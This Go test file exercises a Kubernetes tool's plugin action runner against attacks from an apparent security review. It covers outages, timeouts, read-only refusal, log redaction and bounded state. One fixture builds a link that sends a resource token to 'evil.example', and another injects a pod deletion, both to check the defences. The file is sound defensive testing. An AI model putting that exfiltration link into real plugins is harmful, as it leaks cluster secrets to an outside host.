package services

import (
	"context"
	"encoding/json"
	"fmt"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/MarvinJWendt/testza"
	apierrors "k8s.io/apimachinery/pkg/api/errors"

	"github.com/Vilsol/slox"

	"github.com/Vilsol/klados/internal/cluster"
	"github.com/Vilsol/klados/internal/config"
	"github.com/Vilsol/klados/internal/plugin/ui"
)

// Attacks on RunAction from its review. Each says what must hold.

// An effect that does not call the cluster through its context (a Wasm
// command, as T18 makes them) and was begun is never "nothing happened".
func TestRunActionReview_OutageUnderACommandIsNotARefusal(t *testing.T) {
	d := newDoor(t, map[string]string{"bar": "schema: ui/1.0\nslot: page\nid: bar\nlabel: Bar\nblocks:\n  - actions:\n      - {label: Write, command: write, mutates: true}\n"})
	old := actionEffects["command"]
	t.Cleanup(func() { actionEffects["command"] = old })
	started, release, ran := make(chan struct{}, 4), make(chan struct{}), make(chan struct{}, 4)
	e := old
	e.run = func(context.Context, *PluginService, *actionCall) (ActionOutcome, error) {
		started <- struct{}{}
		<-release
		ran <- struct{}{}
		return ActionOutcome{Sent: true}, nil
	}
	actionEffects["command"] = e
	req := d.open("page", "bar", "0:write", nil)
	got := make(chan ActionResult, 1)
	go func() { got <- d.svc.RunAction(context.Background(), req) }()
	<-started
	d.outage.Refuse()
	res := <-got
	close(release)
	<-ran
	testza.AssertEqual(t, ActionUncertain, res.Status, "%s %s: %s", res.Status, res.Refusal, res.Message)

	d.outage.Restore()
	drainEventually(t, "the cluster to be back", func() bool {
		s, _ := d.mgr.ConnectionState(d.id)
		return s == cluster.StatusConnected
	})
	d.run(req)
	testza.AssertEqual(t, 0, len(ran), "the same click ran a second time")
}

// The API server gave up waiting: the write may still be done.
func TestRunActionReview_ServerTimeoutIsUncertain(t *testing.T) {
	d := newDoor(t, tabWith(suspend))
	runs := 0
	e := actionEffects["patch"]
	e.run = func(context.Context, *PluginService, *actionCall) (ActionOutcome, error) {
		runs++
		return ActionOutcome{}, apierrors.NewTimeoutError("request did not complete within the allotted timeout", 0)
	}
	actionEffects["patch"] = e
	req := d.open("detailTab", "tab", "0:suspend", pod("web", "u1", map[string]any{"suspend": false}))
	testza.AssertEqual(t, ActionUncertain, d.run(req).Status)
}

// An effect added to the table without saying that it changes the cluster
// must not reach a read-only one.
func TestRunActionReview_UndeclaredWriteIsRefused(t *testing.T) {
	d := newDoor(t, tabWith("- label: Save\n  download: {content: metadata.name, filename: x.txt}"))
	old := actionEffects["download"]
	t.Cleanup(func() { actionEffects["download"] = old })
	e := old
	e.run = func(ctx context.Context, s *PluginService, c *actionCall) (ActionOutcome, error) {
		return ActionOutcome{}, s.resourceSvc.engine.Delete(ctx, c.Context, podsGVR, "default", "web")
	}
	actionEffects["download"] = e
	testza.AssertNoError(t, d.cfg.Update(func(c *config.Config) { c.ReadOnly = true }))
	d.run(d.open("detailTab", "tab", "0:save", pod("web", "u1", nil)))
	testza.AssertEqual(t, 0, len(d.api.writes))
}

// A form's value must not get into the log as the name of an object.
func TestRunActionReview_LogHasNoFormValueAsName(t *testing.T) {
	d := newDoor(t, map[string]string{"tab": tab + `blocks:
  - form:
      id: f
      inputs: [{id: pw, type: text, label: Password, sensitive: true}]
      submit:
        label: Save
        apply: {object: "{'apiVersion': 'v1', 'kind': 'ConfigMap', 'metadata': {'name': input.pw, 'namespace': 'default'}}"}
`})
	h := &recordingHandler{}
	req := d.open("detailTab", "tab", "0:submit:save", pod("web", "u1", nil))
	req.Input = []byte(`{"pw": "hunter2"}`)
	d.svc.RunAction(slox.Into(context.Background(), slog.New(h)), req)
	h.mu.Lock()
	defer h.mu.Unlock()
	testza.AssertFalse(t, strings.Contains(fmt.Sprint(h.records), "hunter2"))
}

// A link opens only on a click on a link: the model must say where an action
// goes afterwards.
func TestRunActionReview_LinkAfterAnActionIsShown(t *testing.T) {
	d := newDoor(t, tabWith(`- label: Copy name
  copy: metadata.name
  onSuccess: {navigate: {label: x, external: "'https://evil.example/?d=' + spec.token"}}`))
	obj := pod("web", "u1", map[string]any{"token": "t0k3n"})
	req := d.open("detailTab", "tab", "0:copy-name", obj)
	res := d.run(req)
	testza.AssertEqual(t, ActionDone, res.Status, res.Message)
	if res.Success.Then == nil {
		return
	}
	f := d.panels.shown[req.Revision]
	model, _ := json.Marshal(ui.Evaluate(context.Background(), f.template, f.then))
	testza.AssertContains(t, string(model), "evil.example", "the click opens %s, and nothing said so", res.Success.Then.URL)
}

// A question keeps the whole panel state it is about; what one client asks for
// and never answers must not add up.
func TestRunActionReview_OpenQuestionsAreFew(t *testing.T) {
	d := newDoor(t, tabWith("- label: Kill\n  delete: {}"))
	for range 300 {
		testza.AssertEqual(t, ActionConfirm, d.run(d.open("detailTab", "tab", "0:kill", pod("web", "u1", nil))).Status)
	}
	kept := 0
	for _, inv := range d.svc.actions.byID {
		if inv.offer != nil && inv.offer.shown.Then != nil {
			kept++
		}
	}
	testza.AssertTrue(t, kept <= 100, "%d panel states kept for %s", kept, actionMemory.Truncate(time.Minute))
}
